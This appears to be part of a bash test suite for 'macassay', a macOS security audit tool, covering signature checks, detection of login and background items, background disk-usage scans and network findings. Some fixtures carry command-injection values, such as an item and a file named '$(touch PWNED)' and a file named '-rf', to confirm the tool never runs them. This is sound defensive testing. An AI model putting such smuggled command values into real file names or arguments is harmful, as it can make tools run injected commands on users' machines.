( cd "$X3" && TMP="$X3/w4.tmp"; mkdir -p "$TMP"; FMTS=md; OUT=""; DEFBASE="$X3/w4"; STDOUT=1; ACCEPTED=""; COMPARE=""; FAILON=""
  render_all "$X3/w" > "$X3/w4.stdout" 2>/dev/null )
check "1.5.3 W4 standard output gets the report" has "$X3/w4.stdout" "## Findings"
check "1.5.3 W4 standard output writes no file" [ ! -e "$X3/w4.md" ]

# ---------- 1.5.5 ----------
Y="$T/v155"; mkdir -p "$Y"
unset -f codesign
# G: sig runs codesign only on a file or folder, with no input.
mkfifo "$Y/fifo"
check "1.5.5 G1 named pipe is not a file" [ "$(sig "$Y/fifo")" = "not a file" ]
# G2: the codesign stub reads its input, as codesign does for /dev/stdin, so only the /dev/null input protects the loop.
printf 'a\nb\nc\n' > "$Y/g2"
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
( codesign() { cat > /dev/null; echo "code object is not signed at all"; }; N=0
  while IFS= read -r _; do sig /dev/stdin > /dev/null; N=$((N+1)); done < "$Y/g2"; echo "$N" > "$Y/g2.n" )
check "1.5.5 G2 sig reads none of the loop's input" [ "$(cat "$Y/g2.n")" = 3 ]
printf 'x\n' > "$Y/plain"; mkdir "$Y/plaindir"
check "1.5.5 G3 unsigned file" [ "$(sig "$Y/plain")" = unsigned ]
check "1.5.6 G1 plain folder reads unsigned" [ "$(sig "$Y/plaindir")" = unsigned ]

# L: the login item search has no depth limit, stops at each app's Contents, and matches dot names.
B="$Y/apps"
mkdir -p "$B/.hide/sub/X.app/Contents/Library/LoginItems/L1.app" "$B/a/b/c/d/Deep.app/Contents/Library/LoginItems/L2.app" \
  "$B/Top.app/Contents/Helpers/In.app/Contents/Library/LoginItems/Y.app" "$B/Top.app/Contents/Library/LoginItems/T.app" \
  "$B/Hide.app/Real.app/Contents/Library/LoginItems/L5.app" "$B/Dot.app/Contents/Library/LoginItems/.L.app" \
  "$B/Dot.app/Contents/Library/LaunchAgents" "$B/Empty.app/Contents/MacOS"
touch "$B/Dot.app/Contents/Library/LaunchAgents/.x.plist"
app_login_items "$B" > "$Y/l"
check "1.5.5 L1 app two folders down in a hidden folder" grep -qxF "$B/.hide/sub/X.app/Contents/Library/LoginItems/L1.app" "$Y/l"
check "1.5.5 L2 app four folders down" grep -qxF "$B/a/b/c/d/Deep.app/Contents/Library/LoginItems/L2.app" "$Y/l"
check "1.5.5 L3 app inside an app's bundle not searched" not grep -qF "In.app" "$Y/l"
check "1.5.5 L3 the outer app is listed" grep -qxF "$B/Top.app/Contents/Library/LoginItems/T.app" "$Y/l"
app_login_items "$Y/none" > "$Y/l4"; RC=$?
check "1.5.5 L4 missing root returns success" [ "$RC" -eq 0 ]
check "1.5.5 L4 missing root prints nothing" [ ! -s "$Y/l4" ]
check "1.5.5 L5 app inside a plain folder named .app" grep -qxF "$B/Hide.app/Real.app/Contents/Library/LoginItems/L5.app" "$Y/l"
check "1.5.5 L6 dot-named login item" grep -qxF "$B/Dot.app/Contents/Library/LoginItems/.L.app" "$Y/l"
check "1.5.5 L6 dot-named launch agent plist" grep -qxF "$B/Dot.app/Contents/Library/LaunchAgents/.x.plist" "$Y/l"
check "1.5.5 L7 no glob pattern printed" not grep -qF '*' "$Y/l"
check "1.5.5 L7 app with nothing to list prints nothing" not grep -qF "Empty.app" "$Y/l"
# L9: the app of a login item is the folder above Contents/Library, not the first folder named .app (CR1).
check "1.5.5 L9 app inside a hidden folder under a plain X.app folder" [ "$(login_item_app /A/Vendor.app/.hide/Evil.app/Contents/Library/LoginItems/L.app)" = /A/Vendor.app/.hide/Evil.app ]
check "1.5.5 L9 that app is an unusual path" unusual_path /A/Vendor.app/.hide/Evil.app
check "1.5.5 L9 app of a launch agent plist" [ "$(login_item_app /A/V.app/Contents/Library/LaunchAgents/a.plist)" = /A/V.app ]

# U, A, P: background items. bitem prints one sfltool record: NAME TYPE DISPOSITION IDENTIFIER URL [EXECUTABLE].
BN=0
bitem() { BN=$((BN+1)); printf ' #%s:\n                 Name: %s\n                 Type: %s\n          Disposition: %s\n           Identifier: %s\n                  URL: %s\n' "$BN" "$1" "$2" "$3" "$4" "$5"
  [ -n "${6:-}" ] && printf '      Executable Path: %s\n' "$6"; printf '\n'; }
EA='[enabled, allowed, notified] (0xb)'
# shellcheck disable=SC2016  # the literal $(...) is the hostile name under test
HB='-o $(touch PWNED)'
{ printf '========================\n Records for UID 501 : 0\n========================\n\n Items:\n\n'
  bitem HidA 'app (0x2)' "$EA" 2.com.example.hida 'file:///Users/u/.hide/A.app/'
  bitem SharedA 'agent (0x8)' "$EA" 8.com.example.shared '(null)' /Users/Shared/bin/agent
  bitem LegLD 'legacy daemon (0x10010)' "$EA" 16.com.example.l1 /Library/LaunchDaemons/l1.plist /Users/u/.h1/run
  bitem LegLA 'legacy agent (0x10008)' "$EA" 8.com.example.l2 /Library/LaunchAgents/l2.plist /Users/u/.h2/run
  bitem LegUA 'legacy agent (0x10008)' "$EA" 8.com.example.l3 /Users/u/Library/LaunchAgents/l3.plist /Users/u/.h3/run
  bitem Normal 'app (0x2)' "$EA" 2.com.example.normal 'file:///Applications/Normal.app/'
  bitem NoPath 'background tasks (0x2000)' "$EA" 8192.com.example.np '(null)'
  bitem "$HB" 'app (0x2)' "$EA" 2.com.example.hostile "file:///Users/u/.x/$HB.app/"
  bitem LegOther 'legacy agent (0x10008)' "$EA" 8.com.example.other /Users/other/Library/LaunchAgents/o.plist /Users/other/.h/run
  bitem LegNear 'legacy agent (0x10008)' "$EA" 8.com.example.near /Users/u/Library/LaunchAgentsX/n.plist /Users/u/.hn/run
  bitem AppleCopy 'app (0x2)' "$EA" 2.com.apple.copy 'file:///Users/u/.hide/AppleCopy.app/'
  bitem RealApple 'app (0x2)' "$EA" 2.com.apple.real 'file:///Applications/Real.app/'
  bitem Adhoc 'app (0x2)' "$EA" 2.com.apple.adhoc 'file:///Applications/Adhoc.app/'
  bitem Rel.appex 'quicklook (0x800)' "$EA" 2048.com.apple.rel 'Contents/PlugIns/Rel.appex'
  bitem NoPathApple 'background app refresh (0x1000)' "$EA" 4096.com.apple.np '(null)'
  bitem tftpd 'legacy daemon (0x10010)' "$EA" 16.com.apple.tftpd /Library/LaunchDaemons/tftp.plist /usr/libexec/tftpd
  bitem ZshAgent 'legacy agent (0x10008)' "$EA" 8.com.apple.fake /Users/u/Library/LaunchAgents/com.apple.fake.plist /bin/zsh
  bitem "$(printf 'Evil\t/System/Applications/X.app')" 'app (0x2)' "$EA" 2.com.apple.evil 'file:///Applications/TabReal.app/'
  bitem TabExec 'agent (0x8)' "$EA" 8.com.example.tabexec '(null)' "$(printf '/Users/u/.t\tx/run')"
  bitem DispA 'app (0x2)' '[enabled, disallowed, notified] (0x9)' 2.com.example.dispa 'file:///Applications/DispA.app/'
  bitem DispB 'app (0x2)' "$EA" 2.com.example.dispb 'file:///Applications/DispB.app/'
  bitem LegDot 'legacy daemon (0x10010)' "$EA" 16.com.example.dot /Library/LaunchDaemons/.h.plist /Users/u/.hd/run
  bitem LegVar 'legacy agent (0x10008)' "$EA" 8.com.example.var /Library/LaunchAgents/v.plist /private/var/folders/aa/x/run
  bitem 'Example Inc.' 'developer (0x20)' '[disabled, allowed, not notified] (0x2)' 'Example Inc.' '(null)'
  printf '========================\n Records for UID 502 : 1\n========================\n\n Items:\n\n'
  bitem DispB 'app (0x2)' '[enabled, disallowed, notified] (0x9)' 2.com.example.dispb 'file:///Applications/DispB.app/'
} > "$Y/btm"
# shellcheck disable=SC2329  # btm_report calls this stub in place of the real sig
( sig() { printf '%s\n' "$1" >> "$Y/sig.log"
    case "$1" in /Applications/Real.app|/Users/u/.hide/AppleCopy.app|/usr/libexec/tftpd|/bin/zsh) echo Apple ;;
      /Applications/Adhoc.app|/Applications/TabReal.app) echo "ad hoc" ;; *) echo missing ;; esac; }
  : > "$Y/sig.log"; THOME=/Users/u; btm_items < "$Y/btm" | btm_report "$Y/btx" > "$Y/bo" )
check "1.5.5 U1 hidden-folder URL written without file:// or trailing /" grep -qxF /Users/u/.hide/A.app "$Y/btx"
check "1.5.5 U2 executable in /Users/Shared written" grep -qxF /Users/Shared/bin/agent "$Y/btx"
check "1.5.5 U3 legacy plist in /Library/LaunchDaemons not written" not grep -qF /Users/u/.h1/ "$Y/btx"
check "1.5.5 U3 legacy plist in /Library/LaunchAgents not written" not grep -qF /Users/u/.h2/ "$Y/btx"
check "1.5.5 U3 legacy plist in the user's LaunchAgents not written" not grep -qF /Users/u/.h3/ "$Y/btx"
check "1.5.5 U14 legacy item with a dot-named plist written" grep -qxF /Users/u/.hd/run "$Y/btx"
check "1.5.5 U14 legacy program in /private/var/folders written" grep -qxF /private/var/folders/aa/x/run "$Y/btx"
check "1.5.5 U14 startup table pattern skips /private/var/folders" not startup_unusual /private/var/folders/aa/x/run
check "1.5.5 U14 startup table pattern matches a hidden folder" startup_unusual /Users/u/.h1/run
check "1.5.5 U4 normal path not written" not grep -qF Normal.app "$Y/btx"
check "1.5.5 U4 item with no path not written" not grep -qxF -- - "$Y/btx"
check "1.5.5 U5 hostile path written unchanged" grep -qxF "/Users/u/.x/$HB.app" "$Y/btx"
check "1.5.5 U5 hostile path not run" not [ -e PWNED ]
check "1.5.5 U6 another account's legacy item written" grep -qxF /Users/other/.h/run "$Y/btx"
check "1.5.5 U6 near-miss LaunchAgents folder written" grep -qxF /Users/u/.hn/run "$Y/btx"
check "1.5.5 U7 Apple-signed item in a hidden folder written" grep -qxF /Users/u/.hide/AppleCopy.app "$Y/btx"
check "1.5.5 U7 Apple-signed item not shown" not grep -qF AppleCopy "$Y/bo"
check "1.5.5 A1 Apple-signed item left out" not grep -qF RealApple "$Y/bo"
check "1.5.5 A1 sig got the bare path" grep -qxF /Applications/Real.app "$Y/sig.log"
check "1.5.5 A2 ad hoc com.apple. item shown" grep -qF "| Adhoc |" "$Y/bo"
check "1.5.5 A3 relative URL shown" grep -qF "| Rel.appex |" "$Y/bo"
check "1.5.5 A3 sig not called on a relative URL" not grep -qF Contents/PlugIns "$Y/sig.log"
check "1.5.5 A4 com.apple. item with no path shown" grep -qF "| NoPathApple |" "$Y/bo"
check "1.5.5 A5 sig not called for a non-Apple item" not grep -qF /Users/u/.hide/A.app "$Y/sig.log"
check "1.5.5 A6 legacy com.apple. item shown" grep -qxF "legacy daemon | tftpd | /usr/libexec/tftpd | enabled" "$Y/bo"
check "1.5.5 A6 legacy com.apple. agent running zsh shown" grep -qF "| ZshAgent |" "$Y/bo"
check "1.5.5 A6 sig not called for legacy items" not grep -qE '^(/usr/libexec/tftpd|/bin/zsh)$' "$Y/sig.log"
check "1.5.5 A7 item with no path keeps its fields" grep -qxF "background tasks | NoPath |  | enabled" "$Y/bo"
check "1.5.5 A8 tab in a Name does not move the path" grep -qxF "app | Evil /System/Applications/X.app | file:///Applications/TabReal.app/ | enabled" "$Y/bo"
check "1.5.5 A8 sig got only the real path" not grep -qF /System/Applications/X.app "$Y/sig.log"
check "1.5.5 A8 tab in an Executable Path stays in the path" grep -qxF "/Users/u/.t x/run" "$Y/btx"
check "1.5.5 P1 second word other than allowed shown" grep -qxF "app | DispA | file:///Applications/DispA.app/ | enabled disallowed" "$Y/bo"
check "1.5.5 P2 allowed not shown" grep -qxF "app | Normal | file:///Applications/Normal.app/ | enabled" "$Y/bo"
check "1.5.5 P3 dispositions joined across accounts" grep -qxF "app | DispB | file:///Applications/DispB.app/ | enabled/enabled disallowed" "$Y/bo"
check "1.5.5 developer row left out" not grep -qF "Example Inc." "$Y/bo"
# A9: the real sig on a percent-escaped path that does not exist shows the item.
{ BN=0; bitem Pct 'app (0x2)' "$EA" 2.com.apple.pct 'file:///Applications/My%20App.app/'; } > "$Y/btm9"
btm_items < "$Y/btm9" | btm_report "$Y/btx9" > "$Y/bo9"
check "1.5.5 A9 percent-escaped com.apple. item shown" grep -qF "| Pct |" "$Y/bo9"
# U8: every item is judged, before block caps the lines.
{ BN=0; I=1; while [ "$I" -le 204 ]; do bitem "N$I" 'app (0x2)' "$EA" "2.com.example.n$I" "file:///Applications/N$I.app/"; I=$((I+1)); done
  bitem Last 'app (0x2)' "$EA" 2.com.example.last 'file:///Users/u/.late/Last.app/'; } > "$Y/btm8"
btm_items < "$Y/btm8" | btm_report "$Y/btx8" > "$Y/bo8"
check "1.5.5 U8 btm_report prints every item" [ "$(wc -l < "$Y/bo8" | tr -d ' ')" = 205 ]
check "1.5.5 U8 unusual path past the cap written" grep -qxF /Users/u/.late/Last.app "$Y/btx8"
# U9, U11: the merged MA-PERSISTENCE-023 text.
printf '/Users/u/.hide/X.app\n' > "$Y/lix"; printf '/Users/u/.hide/X.app\n/Users/u/.o/B.app\n' > "$Y/btx9b"
unusual_login_items "$Y/lix" "$Y/btx9b" > "$Y/u9"
check "1.5.5 U9 a path from both sources listed once" [ "$(grep -o '/Users/u/.hide/X.app' "$Y/u9" | wc -l | tr -d ' ')" = 1 ]
check "1.5.5 U9 finding text" grep -qxF "Login or background item in an unusual path: /Users/u/.hide/X.app,/Users/u/.o/B.app" "$Y/u9"
unusual_login_items "$Y/lix" "$Y/nobtx" > "$Y/u11" 2> "$Y/u11.err"
check "1.5.5 U11 missing BTX lists the login item path" grep -qxF "Login or background item in an unusual path: /Users/u/.hide/X.app" "$Y/u11"
check "1.5.5 U11 missing BTX writes nothing to stderr" [ ! -s "$Y/u11.err" ]
: > "$Y/lix0"; unusual_login_items "$Y/lix0" "$Y/nobtx" > "$Y/u0"
check "1.5.5 U9 no paths prints nothing" [ ! -s "$Y/u0" ]
btm_items < /dev/null | btm_report "$Y/btx12" > "$Y/bo12"
check "1.5.5 U12 empty dump prints nothing" [ ! -s "$Y/bo12" ]
empty_file() { [ -f "$1" ] && [ ! -s "$1" ]; }
check "1.5.5 U12 empty dump leaves BTX empty" empty_file "$Y/btx12"
check "1.5.5 U10 sfltool skip row names MA-PERSISTENCE-023" grep -q $'^sfltool dumpbtm\t.*MA-PERSISTENCE-023' <<< "$SKIP_IDS"
check "1.5.5 U13 guidance line names background items" grep -qE $'MA-PERSISTENCE-023\\\\t.*background item' macassay
check "1.5.5 U13 CHECKS.md row names background items" grep -qE 'MA-PERSISTENCE-023.*background item' docs/CHECKS.md

# ---------- 1.5.6: disk usage in the background, two fewer sudo rules, sig ----------
Z="$T/156"; mkdir -p "$Z/bin" "$Z/s"
# R: no du rules, no rule for the macassay file itself (ACCTS lists it, as a reinstall does).
check "1.5.6 R1 no du rule" hasnt "$T/f1" "/usr/bin/du"
check "1.5.6 R2 rule for another sudoers.d file" has "$T/f1" "/bin/cat /etc/sudoers.d/extra_rules"
check "1.5.6 R2 no rule for the macassay file" not grep -q '^    /bin/cat /etc/sudoers.d/macassay' "$T/f1"
check "1.5.6 R5 no du skip rows" not grep -qE $'^du (/Users|system folders)\t' <<< "$SKIP_IDS"
check "1.5.6 R5 no privileged du call" not grep -qF 'priv "du' macassay
check "1.5.6 R6 SUDOERS.md drops the always-included note" not grep -qF 'always includes' docs/SUDOERS.md

# blk FILE TITLE: the lines of the block whose title starts with TITLE.
blk() { awk -v t="**$2" 'index($0, t) == 1 {f = 1; next} f && /^```text$/ {g = 1; next} g && /^```$/ {exit} g {print}' "$1"; }
mkb() { dd if=/dev/zero of="$1" bs=1024 count="$2" 2>/dev/null; }
TMP="$Z/tmp"; mkdir -p "$TMP"; BODY="$Z/body"; FIND="$Z/find"; SKIPS="$Z/skips"; : > "$FIND"; : > "$SKIPS"
printf 'l1\nl2\nl3\n' > "$Z/body0"
# B: the real du on fixture folders.
H="$Z/h1"; mkdir -p "$H/Library/Caches" "$Z/sysA" "$Z/sysB/locked"
mkb "$H/big" 2048; mkb "$H/.hidden" 1024; mkb "$H/Library/Caches/c" 1024; printf 'x' > "$H/small"
printf 'x' > "$H/\$(touch PWNED)"; printf 'x' > "$H/-rf"
mkb "$Z/sysA/a" 512; mkb "$Z/sysB/b" 256; chmod 000 "$Z/sysB/locked"
/usr/bin/du -sh -x "$Z/sysB" > /dev/null 2>&1; RC=$?
check "1.5.6 B4 du exits 1 on an unreadable folder" [ "$RC" -eq 1 ]
THOME="$H"; cp "$Z/body0" "$BODY"; DU_LINE=2
du_start "$H" "$Z/sysA" "$Z/sysB" 2> "$Z/bs.err"; du_finish 2> "$Z/b.err"
chmod 755 "$Z/sysB/locked"
blk "$BODY" "Largest items in" > "$Z/hb"; blk "$BODY" "Top-level usage" > "$Z/sb"
check "1.5.6 B1 home block has seven lines" [ "$(grep -c . "$Z/hb")" -eq 7 ]
check "1.5.6 B1 big comes first" [ "$(head -1 "$Z/hb")" = "$(printf '2.0M\tbig')" ]
check "1.5.6 B1 hidden file, Library, and its subfolder at 1.0M" [ "$(grep -c $'^1.0M\t\\(.hidden\\|Library\\|Library/Caches\\)$' "$Z/hb")" -eq 3 ]
check "1.5.6 B1 small comes after the 1.0M lines" [ "$(grep -n $'\tsmall$' "$Z/hb" | cut -d: -f1)" -gt "$(grep -n $'^1.0M' "$Z/hb" | tail -1 | cut -d: -f1)" ]
# shellcheck disable=SC2016  # the file name is literal text
check "1.5.6 B3 hostile name listed unchanged" grep -qF '$(touch PWNED)' "$Z/hb"
check "1.5.6 B3 dash name listed" grep -qx $'.*\t-rf' "$Z/hb"
check "1.5.6 B3 no PWNED file in the home folder" [ ! -e "$H/PWNED" ]
check "1.5.6 B3 no PWNED file in the suite's folder" [ ! -e PWNED ]
check "1.5.6 B2 system block lists both folders and nothing else" [ "$(cut -f2 "$Z/sb" | sort | tr '\n' ' ')" = "$Z/sysA $Z/sysB " ]
check "1.5.6 B2 system block title says partial" grep -qF '**Top-level usage (partial' "$BODY"
check "1.5.6 B4 no du error line in the body" not grep -q '^du:' "$BODY"
check "1.5.6 B4 du errors go nowhere" [ ! -s "$Z/bs.err" ]
check "1.5.6 B5 no finding written" [ ! -s "$FIND" ]
check "1.5.6 B5 no skip written" [ ! -s "$SKIPS" ]
check "1.5.6 B7 nothing on stderr" [ ! -s "$Z/b.err" ]
check "1.5.6 B10 lines 1 and 2 stay first" [ "$(head -2 "$BODY")" = "$(printf 'l1\nl2')" ]
check "1.5.6 B10 a blank line follows line 2" [ "$(sed -n 3p "$BODY")" = "" ]
check "1.5.6 B10 home block after line 2" [ "$(grep -n '^\*\*Largest items' "$BODY" | cut -d: -f1)" -gt 2 ]
check "1.5.6 B10 line 3 comes last" [ "$(tail -1 "$BODY")" = l3 ]
check "1.5.6 B8 DU_PIDS emptied" [ -z "$DU_PIDS" ]
check "1.5.6 B8 DU_LINE emptied" [ -z "$DU_LINE" ]
cp "$BODY" "$Z/b8"; du_finish
check "1.5.6 B8 second du_finish changes nothing" cmp -s "$BODY" "$Z/b8"
DU_LINE=""; du_finish
check "1.5.6 B9 empty DU_LINE changes nothing" cmp -s "$BODY" "$Z/b8"
THOME="$Z/nohome"; cp "$Z/body0" "$BODY"; DU_LINE=1
du_start "$Z/nohome" "$Z/sysA"; du_finish; RC=$?
check "1.5.6 B6 missing home folder returns 0" [ "$RC" -eq 0 ]
check "1.5.6 B6 missing home folder reads none" grep -qF "(top 25): none" "$BODY"
# P: body_insert copies bytes and places FILE by line number only.
printf 'a\nb\nc\nd\ne\n' > "$BODY"; printf 'X\nY\n' > "$Z/ins"
body_insert 3 "$Z/ins"; printf 'a\nb\nc\nX\nY\nd\ne\n' > "$Z/p1"
check "1.5.6 P1 FILE after line 3" cmp -s "$BODY" "$Z/p1"
printf 'a\n\377b\nc\nd\n\377e\n' > "$BODY"; LC_ALL=en_US.UTF-8 body_insert 3 "$Z/ins"; printf 'a\n\377b\nc\nX\nY\nd\n\377e\n' > "$Z/p2"
check "1.5.6 P2 invalid bytes kept under a UTF-8 locale" cmp -s "$BODY" "$Z/p2"
cp "$BODY" "$Z/p3"; : > "$Z/empty"; body_insert 2 "$Z/empty"
check "1.5.6 P3 empty FILE changes nothing" cmp -s "$BODY" "$Z/p3"

# K: du_stop. The stub reports its ID on a ready pipe, then blocks on a release pipe; it picks the pipes by folder.
cat > "$Z/bin/du" <<'STUB'
#!/bin/bash
k=sys; [ "$PWD" = "$STUB_HOME" ] && k=home
echo $$ >> "$STUB_LOG"; echo $$ > "$STUB_DIR/$k.ready"; read -r _ < "$STUB_DIR/$k.release"; printf '1.0K\tstub-%s\n' "$k"
STUB
chmod 755 "$Z/bin/du"; mkfifo "$Z/s/home.ready" "$Z/s/home.release" "$Z/s/sys.ready" "$Z/s/sys.release"
export STUB_HOME="$Z/sh" STUB_DIR="$Z/s" STUB_LOG="$T/stubs"; mkdir -p "$STUB_HOME"
alive() { kill -0 "$1" 2>/dev/null; }
OPATH="$PATH"; PATH="$Z/bin:$PATH"
du_start "$STUB_HOME" "$Z/sysA"; read -r P1 < "$Z/s/home.ready"; read -r P2 < "$Z/s/sys.ready"
du_stop
check "1.5.6 K1 du_stop stops both stubs" not alive "$P1"
check "1.5.6 K1 second stub stopped" not alive "$P2"
du_start_noexec() { local h="$1"; shift
  ( cd "$h" && du -sh -x -- .[!.]* * Library/* ) > "$TMP/du.home" 2>/dev/null &
  DU_PIDS="$!"; du -sh -x -- "$@" > "$TMP/du.sys" 2>/dev/null & DU_PIDS="$DU_PIDS $!"; }
du_start_noexec "$STUB_HOME" "$Z/sysA"; read -r P1 < "$Z/s/home.ready"; read -r P2 < "$Z/s/sys.ready"
du_stop
check "1.5.6 K1 without exec the stub outlives du_stop, so K1 can fail" alive "$P1"
kill "$P1" 2>/dev/null
DU_PIDS=""; du_stop > "$Z/k2" 2>&1; RC=$?
check "1.5.6 K2 empty DU_PIDS returns 0" [ "$RC" -eq 0 ]
check "1.5.6 K2 empty DU_PIDS prints nothing" [ ! -s "$Z/k2" ]
# K5 and K6 log the IDs that du_stop would kill: a killed process stays visible to kill -0 until it is reaped.
# shellcheck disable=SC2329  # du_stop calls these wrappers in place of the builtins
logkill() { kill() { echo "$*" >> "$Z/kill.log"; }; wait() { :; }; }
( "$Z/bin/du" < /dev/null > /dev/null 2>&1 & ); read -r P5 < "$Z/s/sys.ready"
: > "$Z/kill.log"; logkill; DU_PIDS="$P5"; du_stop; unset -f kill wait
check "1.5.6 K5 du_stop does not kill an ID that is not a job" [ ! -s "$Z/kill.log" ]
kill "$P5" 2>/dev/null
"$Z/bin/du" < /dev/null > /dev/null 2>&1 & J6=$!; read -r _ < "$Z/s/sys.ready"
: > "$Z/kill.log"; logkill; DU_PIDS="$P1"; du_stop; unset -f kill wait
check "1.5.6 K6 du_stop kills no job outside DU_PIDS, such as the watchdog" [ ! -s "$Z/kill.log" ]
kill "$J6" 2>/dev/null; wait "$J6" 2>/dev/null
# B7: du_finish waits for running scans; a wait wrapper releases the stubs first, once.
cp "$Z/body0" "$BODY"; DU_LINE=3; THOME="$STUB_HOME"
du_start "$STUB_HOME" "$Z/sysA"; read -r P1 < "$Z/s/home.ready"; read -r P2 < "$Z/s/sys.ready"
# The wrapper releases only the stub whose ID du_finish waits for, so a skipped wait leaves that stub's line out.
# shellcheck disable=SC2329  # du_finish calls this wrapper in place of the wait builtin
wait() { case "$1" in "$P1") echo go > "$Z/s/home.release" ;; "$P2") echo go > "$Z/s/sys.release" ;; esac; builtin wait "$@"; }
du_finish 2> "$Z/b7.err"; unset -f wait
check "1.5.6 B7 du_finish waited for the home scan" grep -qF 'stub-home' "$BODY"
check "1.5.6 B7 du_finish waited for the system scan" grep -qF 'stub-sys' "$BODY"
check "1.5.6 B7 nothing on stderr" [ ! -s "$Z/b7.err" ]
# K3: TERM, HUP, and an error exit each run the trap, which stops the scans and removes the temp folder.
mkfifo "$Z/s/k3.ready"
cat > "$Z/k3.sh" <<'K3'
MACASSAY_LIB=1 . ./macassay
PATH="$1:$PATH"; TMP=$(mktemp -d "$2/k3.XXXXXX"); echo "$TMP" > "$2/k3.tmp"
trap 'du_stop; rm -rf "$TMP"' EXIT
du_start "$STUB_HOME" "$2"; echo "$DU_PIDS" > "$2/k3.pids"
[ "$3" = exit ] && exit 1
echo ready > "$STUB_DIR/k3.ready"; wait
K3
for sg in TERM HUP; do
  /bin/bash "$Z/k3.sh" "$Z/bin" "$Z" < /dev/null > /dev/null 2>&1 & K3P=$!
  read -r P1 < "$Z/s/home.ready"; read -r P2 < "$Z/s/sys.ready"; read -r _ < "$Z/s/k3.ready"
  kill -"$sg" "$K3P"; wait "$K3P" 2>/dev/null
  check "1.5.6 K3 $sg stops the scans" not alive "$P1"
  check "1.5.6 K3 $sg stops the second scan" not alive "$P2"
  check "1.5.6 K3 $sg removes the temp folder" [ ! -d "$(cat "$Z/k3.tmp")" ]
done
/bin/bash "$Z/k3.sh" "$Z/bin" "$Z" exit < /dev/null > /dev/null 2>&1
read -r K3A K3B < "$Z/k3.pids"
check "1.5.6 K3 an error exit stops the scans" not alive "$K3A"
check "1.5.6 K3 an error exit stops the second scan" not alive "$K3B"
check "1.5.6 K3 an error exit removes the temp folder" [ ! -d "$(cat "$Z/k3.tmp")" ]
PATH="$OPATH"
check "1.5.6 K4 the EXIT trap stops the scans before removing the temp folder" grep -qxF "trap 'du_stop; rm -rf \"\$TMP\"' EXIT" macassay

# G: sig judges codesign by exit status, the error text after the path, and whole lines.
G="$Z/g"; mkdir -p "$G/E.app/Contents" "$G/U.app/Contents/MacOS" "$G/x Platform identifier" "$G/y Signature=adhoc" "$G/not signed"
printf '#!/bin/sh\n' > "$G/U.app/Contents/MacOS/U"; chmod 755 "$G/U.app/Contents/MacOS/U"
/usr/libexec/PlistBuddy -c 'Add :CFBundleExecutable string U' -c 'Add :CFBundleIdentifier string test.u' "$G/U.app/Contents/Info.plist" > /dev/null
check "1.5.6 G2 app folder without Info.plist reads unsigned" [ "$(sig "$G/E.app")" = unsigned ]
check "1.5.6 G3 unsigned bundle reads unsigned" [ "$(sig "$G/U.app")" = unsigned ]
check "1.5.6 G4 Apple app reads Apple" [ "$(sig /System/Applications/Calculator.app)" = Apple ]
check "1.5.6 G6 folder named Platform identifier reads unsigned" [ "$(sig "$G/x Platform identifier")" = unsigned ]
check "1.5.6 G6 folder named Signature=adhoc reads unsigned" [ "$(sig "$G/y Signature=adhoc")" = unsigned ]
cp /bin/ls "$G/not signed/ls"; codesign --remove-signature "$G/not signed/ls" 2>/dev/null; codesign -f -s - "$G/not signed/ls" 2>/dev/null
check "1.5.6 G7 ad hoc binary in a folder named not signed reads ad hoc" [ "$(sig "$G/not signed/ls")" = "ad hoc" ]
printf 'x' > "$G/g9"
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
G9=$( codesign() { printf 'Executable=/t/x Platform identifier/b\nTeamIdentifier=ABCDE12345\n'; return 0; }; sig "$G/g9" )
check "1.5.6 G9 Team ID wins over a path that holds Platform identifier" [ "$G9" = "Team ABCDE12345" ]
# shellcheck disable=SC2329  # sig calls this stub in place of the real codesign
G10=$( codesign() { printf '%s: Permission denied\nTeamIdentifier=ABCDE12345\n' "$1"; return 1; }; sig "$G/g9" )
check "1.5.6 G10 a failed codesign call reads unreadable" [ "$G10" = unreadable ]
# shellcheck disable=SC2016  # a literal line of the script
check "1.5.6 G5 MA-PERSISTENCE-022 still collects unsigned apps" grep -qF 'case "$s" in unsigned|"ad hoc") echo "${app##*/}" >> "$TMP/liu"' macassay

# Multi-VLAN checks (dev/features/multi-vlan-tests.md). Every fixture is synthetic: documentation addresses and made-up MACs.
N="$T/mv"; mkdir -p "$N"
MACRE='([0-9a-f]{1,2}:){5}[0-9a-f]{1,2}'
# V: IP forwarding.
check "1.6 V1 forwarding off gives nothing" [ -z "$(fwd_judge 0 0 0 0)" ]
check "1.6 V2 IPv4 forwarding is MEDIUM" [ "$(fwd_judge 1 0 "" 0 | cut -f1)" = MEDIUM ]
check "1.6 V2 the text names IPv4" [ -n "$(fwd_judge 1 0 "" 0 | grep -F 'IPv4 forwarding')" ]
check "1.6 V3 IPv6 only names IPv6" [ -n "$(fwd_judge 0 1 "" 0 | grep -F 'IPv6 forwarding is on')" ]
check "1.6 V4 Internet Sharing on gives nothing" [ -z "$(fwd_judge 1 1 1 0)$(fwd_judge 1 0 true 0)" ]
check "1.6 V5 a VM network bridge makes it LOW" [ "$(fwd_judge 1 0 0 1 | cut -f1)" = LOW ]
check "1.6 V5 the LOW text names VM networking" [ -n "$(fwd_judge 1 0 0 1 | grep -F 'VM network bridge')" ]
cat > "$N/v6old.json" <<'EOF'
{"schema": "macassay-report/1", "host": "mini", "date": "2026-11-30 09:00 PST", "options": {},
 "findings": [{"id": "MA-NETWORK-006", "severity": "MEDIUM", "section": "Network", "text": "IPv4 forwarding is on"}]}
EOF
mkfix "$N/v6"
# shellcheck disable=SC2034  # render_all reads these globals
( TMP="$N/v6.tmp"; mkdir -p "$TMP"; compare_load "$N/v6old.json"; FMTS="json"; OUT="$N/v6base"; DEFBASE=x
  STDOUT=0; FAILON=""; COMPARE="$N/v6old.json"; render_all "$N/v6" 2>/dev/null )
check "1.6 V6 --compare lists MA-NETWORK-006 as resolved" grep -q $'^resolved\tMA-NETWORK-006\t' "$N/v6.tmp/render/changes.tsv"

# W: bridges. The ifconfig text has the shape of a Mac with a Thunderbolt Bridge.
cat > "$N/ifc" <<'EOF'
lo0: flags=8049<UP,LOOPBACK,RUNNING,MULTICAST> mtu 16384
	inet 127.0.0.1 netmask 0xff000000
	inet6 ::1 prefixlen 128
	inet6 fe80::1%lo0 prefixlen 64 scopeid 0x1
en0: flags=8863<UP,BROADCAST,SMART,RUNNING,SIMPLEX,MULTICAST> mtu 1500
	ether 02:00:5e:00:00:01
	inet6 fe80::5e:ff:fe00:1%en0 prefixlen 64 secured scopeid 0xb
	inet 192.0.2.40 netmask 0xffffff00 broadcast 192.0.2.255
	status: active
